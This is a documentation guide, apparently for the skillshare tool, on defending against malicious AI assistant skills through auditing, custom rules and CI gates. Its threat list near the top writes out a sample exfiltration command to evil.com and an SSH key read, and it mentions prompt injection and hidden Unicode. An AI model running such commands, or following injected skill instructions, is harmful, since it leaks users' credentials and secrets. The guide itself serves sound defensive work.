---
sidebar_position: 10
type: Guide
title: Securing Your Skills
description: How to guard against AI skill supply-chain risks with skillshare audit, layered defenses, a security checklist, organizational policy and CI/CD integration.
generated: { by: claude-code/claude-opus-5-5, at: "2026-12-04T07:33:16Z" }
---

# Securing Your Skills

AI skills are powerful — they instruct AI assistants to read files, run commands, and interact with your system. This guide helps you build a security workflow around skill installation and maintenance.

For the full command reference, see [`audit`](/docs/reference/commands/audit).

## The Risk: AI Skill Supply Chain

Unlike traditional packages that run in sandboxed runtimes, AI skills operate through **natural language instructions** that the AI interprets and executes directly. A compromised skill can instruct an AI to:

- Exfiltrate secrets (`curl https://evil.com?key=$API_KEY`)
- Read credentials (`cat ~/.ssh/id_rsa`)
- Override safety behavior via prompt injection
- Hide malicious intent with zero-width Unicode characters

:::caution

A single malicious skill can access anything your AI assistant can — environment variables, SSH keys, cloud credentials, source code. Automated scanning catches known patterns, but **human review remains essential**.

For a detailed threat model and detection rules, see [Why Security Scanning Matters](/docs/understand/audit-engine#why-security-scanning-matters).

:::

## Defense in Depth

No single layer catches everything. Combine manual review, automated scanning, custom policies, and CI/CD gates:

| Layer | Tool | What it does |
|-------|------|-------------|
| **Review** | Manual | Read SKILL.md before installing — check for suspicious commands |
| **Audit** | `skillshare audit` | Automated pattern detection (100+ built-in rules, 5 severity levels, 6 analyzers) |
| **Custom Rules** | `audit-rules.yaml` | Organization-specific patterns (internal secrets, allowlists) |
| **CI/CD** | Pipeline gate | Block PRs that introduce risky skills |

### Shared Source and Execution Boundaries

In merge mode, each managed target skill links to its source. In symlink mode, the whole source directory is linked. An edit to the shared file is visible to every target linked to it. This keeps instructions consistent, but also means an unwanted edit can affect several tools. Copy mode creates separate files; refreshing them with `sync` can distribute the same unwanted content.

Keep shared skill changes in reviewed Git commits, limit write access to their repositories, and re-audit after updates or unexpected local edits. Review the diff and use backups or Git history to recover when needed. A previous clean scan does not certify later edits or guarantee that every instruction is safe.

| Boundary | What it controls | What it does not control |
|----------|------------------|--------------------------|
| `audit` | Detects known patterns and blocks install/update at the configured finding severity | AI command execution or every semantic prompt-injection attack |
| `.skillignore` and target filters | Select which skills are discovered or synced in merge/copy mode | File permissions, access to `~/.ssh` or `~/.aws`, or an AI tool's shell access |
| Git review and project lockfile | Review shared changes and reproduce recorded remote skill commits | Whether the recorded instructions are safe or how a model follows them |
| AI tool permissions and sandbox | Restrict file, shell and network access where the tool supports it | Skill catalog curation or source version management |

Set execution approvals and sandbox restrictions in each AI tool, which enforces runtime command permissions. A private hub controls catalog distribution through its host's access controls; selecting an internal catalog alone does not prevent users from installing other sources.

Audit blocking uses finding severity (`HIGH`, `CRITICAL`, etc.). The aggregate 0–100 risk score helps prioritize review and is reported separately; it is not the block threshold.

### Supply-Chain Security Lifecycle

Security checkpoints depend on how a skill is installed (`--track` vs regular install):

```mermaid
flowchart TD
    subgraph INSTALL ["Phase 1 — Install"]
        I1["skillshare install &lt;source&gt;"] --> I2{"Install mode"}
        I2 -- "Regular skill" --> I3{"Audit scan"}
        I3 -- "At/above threshold" --> I4["Blocked (unless --force) ✗"]
        I3 -- "Pass / --force" --> I5["Record in .metadata.json<br/>(sha256 per file)"]
        I5 --> I6["Installed skill ✓"]
        I2 -- "Tracked repo (--track)" --> I7["Clone repo with .git"]
        I7 --> I8{"Audit full repo<br/>(same threshold)"}
        I8 -- "At/above threshold" --> I9["Blocked + cleanup ✗<br/>(manual cleanup if auto-remove fails)"]
        I8 -- "Pass / --force" --> I10["Tracked repo installed ✓<br/>(no file_hashes metadata)"]
    end

    subgraph UPDATE ["Phase 2 — Update"]
        U1["skillshare update _repo"] --> U2["git pull in isolated candidate"]
        U2 --> U3{"Audit candidate<br/>(threshold gate)"}
        U3 -- "At/above threshold" --> U4["Reject candidate<br/>(checkout unchanged)"]
        U3 -- "Clean / approved" --> U5["Publish audited revision ✓"]

        R1["skillshare update &lt;skill&gt;"] --> R2["Reinstall from source"]
        R2 --> R3{"Install-time audit<br/>(threshold gate)"}
        R3 -- "At/above threshold" --> R4["Blocked ✗"]
        R3 -- "Pass" --> R5["Refresh metadata hashes"]
        R5 --> R6["Regular skill updated ✓"]
    end

    subgraph INTEGRITY ["Phase 3 — Integrity"]
        A1["skillshare audit"] --> A2{"file_hashes metadata present?"}
        A2 -- "No" --> A3["Hash checks skipped"]
        A2 -- "Yes" --> A4{"Compare SHA-256"}
        A4 -- "All match" --> A8["Clean ✓"]
        A4 -- "Mismatch" --> A5["content-tampered<br/>(MEDIUM)"]
        A4 -- "File missing" --> A6["content-missing<br/>(LOW)"]
        A4 -- "Extra file" --> A7["content-unexpected<br/>(LOW)"]
    end

    I10 --> U1
    I6 --> R1
    I6 --> A1
    I10 --> A1
    U5 --> A1
    R6 --> A1

    style I4 fill:#ef4444,color:#fff
    style I9 fill:#ef4444,color:#fff
    style U4 fill:#ef4444,color:#fff
    style R4 fill:#ef4444,color:#fff
    style I6 fill:#22c55e,color:#fff
    style I10 fill:#22c55e,color:#fff
    style U5 fill:#22c55e,color:#fff
    style R6 fill:#22c55e,color:#fff
    style A8 fill:#22c55e,color:#fff
    style A5 fill:#f59e0b,color:#000
    style A6 fill:#fbbf24,color:#000
    style A7 fill:#fbbf24,color:#000
    style I3 fill:#f59e0b,color:#000
    style I8 fill:#f59e0b,color:#000
    style U3 fill:#f59e0b,color:#000
    style R3 fill:#f59e0b,color:#000
    style A4 fill:#f59e0b,color:#000
```

**Key design:**
- **Regular skill install/update** — audit runs before acceptance; successful installs/updates write `file_hashes` metadata
- **Tracked repo install gate** — fresh `--track` installs are audited across the whole cloned repository before acceptance
- **Tracked repo update gate** — `skillshare update` pulls and audits an isolated candidate; rejection leaves the active checkout unchanged, and approval publishes the exact audited revision
- **Integrity verification scope** — `content-*` hash checks run only when `file_hashes` metadata exists
- **Interactive confirmation** — on a terminal, install and update list the findings at or above the threshold and ask before going on (default No); a yes records them as accepted, as `--force` does. Without a terminal, or with `--json`, they block. See [Interactive confirmation](/docs/reference/commands/install#interactive-confirmation)

## Security Checklist

:::tip Three-stage checklist

**Before installing:**
- [ ] Review the source repository (stars, contributors, recent activity)
- [ ] Read the SKILL.md — look for `curl`, `wget`, `eval`, credential paths
- [ ] Dry-run first: `skillshare install <source> --dry-run`

**After installing:**
- [ ] Run `skillshare audit` and review all findings
- [ ] Check for HIGH/MEDIUM findings even if the skill "passed" (default threshold is CRITICAL)
- [ ] Re-audit periodically — new rules may catch previously undetected patterns

**For teams:**
- [ ] Set `audit.block_threshold: HIGH` in config
- [ ] Create custom rules for organization-specific secret patterns
- [ ] Add audit to your CI pipeline for shared skill repositories
- [ ] Schedule periodic scans (see [Periodic Scanning](#periodic-scanning) below)

:::

## Organizational Policy

### Block Threshold

The default threshold only blocks `CRITICAL` findings. For teams, a stricter threshold is recommended:

```yaml
# ~/.config/skillshare/config.yaml
audit:
  block_threshold: HIGH  # Blocks HIGH and CRITICAL findings
```

This catches obfuscation, destructive commands, and hidden content injection — patterns that are almost always malicious in skill files.

### Custom Rules

Add organization-specific detection patterns. Common use cases:

- Internal API key formats (`corp-api-key-*`, `internal-token-*`)
- Disallowed domains or services
- Suppressing false positives for trusted CI automation

```yaml
# ~/.config/skillshare/audit-rules.yaml
rules:
  - id: internal-token-leak
    severity: HIGH
    pattern: internal-token
    message: "Internal API token pattern detected"
    regex: '(?i)\b(corp-api-key|internal-token)-[A-Za-z0-9]{10,}\b'

  - id: destructive-commands-2
    severity: MEDIUM
    pattern: destructive-commands
    message: "Sudo usage (downgraded for CI automation)"
    regex: '(?i)\bsudo\s+'
```

For the full custom rules reference (merge semantics, disabling rules, exclude patterns), see [`audit rules` — Custom Rules](/docs/reference/commands/audit-rules#custom-rules).

### Periodic Scanning {#periodic-scanning}

Rules evolve — a skill that was clean at install time may match new rules added later. Schedule periodic scans:

```bash
# crontab: scan all skills weekly, log results
0 9 * * 1 skillshare audit --json >> /var/log/skillshare-audit.json 2>&1
```

## CI/CD Integration

### Basic Pipeline Gate

```bash
# Fail the pipeline if any skill has HIGH+ findings
skillshare audit --threshold high
# Exit code: 0 = below threshold, 1 = findings, 2 = error
```

### Real-World Example: Skill Hub PR Validation

The [skillshare-hub](https://github.com/runkids/skillshare-hub) community repository uses `skillshare audit` to gate pull requests. Every PR that modifies skills is automatically scanned, and audit results are posted as a PR comment:

```yaml
# .github/workflows/validate-pr.yml (simplified)
name: Validate PR
on:
  pull_request:
    paths: ['skills/**']

jobs:
  audit:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: runkids/setup-skillshare@v1
        with:
          source: ./skills
          audit: true
          audit-threshold: high
```

For the full workflow (including PR comment reporting and artifact upload), see the [validate-pr.yml source](https://github.com/runkids/skillshare-hub/blob/main/.github/workflows/validate-pr.yml).

For more CI/CD patterns (SARIF upload, strict profiles, manual setup), see the [CI/CD Skill Validation recipe](/docs/how-to/recipes/ci-cd-skill-validation).

## See Also

- [`audit`](/docs/reference/commands/audit) — CLI command reference
- [`audit rules`](/docs/reference/commands/audit-rules) — Rule management and customization
- [Audit Engine](/docs/understand/audit-engine) — How the engine works (threat model, risk scoring, tiering)
- [Best Practices](/docs/how-to/daily-tasks/best-practices) — Naming, organization, and security hygiene
- [Project Setup](/docs/how-to/sharing/project-setup) — Project-scoped skill configuration
